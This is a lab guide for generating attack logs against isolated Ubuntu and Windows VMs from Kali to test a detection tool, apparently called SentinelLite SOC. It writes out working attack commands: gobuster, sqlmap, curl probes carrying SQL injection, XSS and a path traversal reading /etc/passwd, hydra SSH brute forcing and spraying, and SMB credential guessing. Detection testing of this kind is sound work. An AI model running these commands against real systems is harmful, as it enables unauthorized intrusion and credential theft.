# Attack Simulation Lab Guide (Kali -> Ubuntu / Windows)

> **Disclaimer:** Run all commands strictly inside an isolated lab environment (e.g., VirtualBox/VMware Host-Only network `192.168.56.0/24`) against systems you own or have explicit authorization to test.

## 1. Lab Topology
- **Attacker VM (Kali Linux):** `192.168.56.101`
- **Target Linux Server (Ubuntu 22.04 + Nginx + OpenSSH):** `192.168.56.10`
- **Target Windows Server / DC (`WIN-DC01`):** `192.168.56.20`

---

## 2. Stage 1 — Web Reconnaissance & Exploitation (`access.log`)

### A. Directory Bruteforce (Triggers `T1595` & `T1595.003`)
```bash
gobuster dir -u http://192.168.56.10/ -w /usr/share/wordlists/dirb/common.txt -t 10
```

### B. SQL Injection, XSS, and Path Traversal Probes (Triggers `T1190`)
```bash
# SQL Injection via sqlmap (URL-encoded payload)
sqlmap -u "http://192.168.56.10/login?user=admin" --batch --level=1

# Manual URL-encoded SQLi, XSS, and Path Traversal tests
curl -i "http://192.168.56.10/login?user=admin%27%20OR%201%3D1"
curl -i "http://192.168.56.10/profile?bio=%3Cscript%3Ealert(1)%3C/script%3E"
curl -i "http://192.168.56.10/download?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd"
```

---

## 3. Stage 2 — SSH Brute Force & Post-Brute-Force Login (`auth.log`)

### A. SSH Password Guessing (Triggers `T1110.001`)
```bash
hydra -l ubuntu -P /usr/share/wordlists/rockyou.txt -t 4 ssh://192.168.56.10
```

### B. SSH Password Spraying (Triggers `T1110.003`)
```bash
hydra -L users.txt -p 'Summer2026!' -t 2 ssh://192.168.56.10
```

### C. Simulated Compromise Login (Triggers `T1078`)
```bash
ssh ubuntu@192.168.56.10
```

---

## 4. Stage 3 — Windows RDP/SMB Authentication Events (`win_sec.csv`)

### A. Generate Failed & Successful Logon Events (4625 / 4624)
```bash
# From Kali using CrackMapExec / NetExec or xfreerdp
nxc smb 192.168.56.20 -u Administrator -p passwords.txt
```

### B. Export Windows Security Log to CSV (PowerShell on Target)
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624,4625} -MaxEvents 500 |
  Select-Object TimeCreated, Id, MachineName,
    @{N='TargetUserName';E={$_.Properties[5].Value}},
    @{N='IpAddress';E={$_.Properties[19].Value}},
    @{N='LogonType';E={$_.Properties[8].Value}},
    Message |
  Export-Csv -Path C:\Temp\simulated_win_sec.csv -NoTypeInformation
```

---

## 5. Run SentinelLite SOC Against Captured Logs
```bash
python -m src.cli --log-type all --offline --enrich-private-mock --output-dir output
```
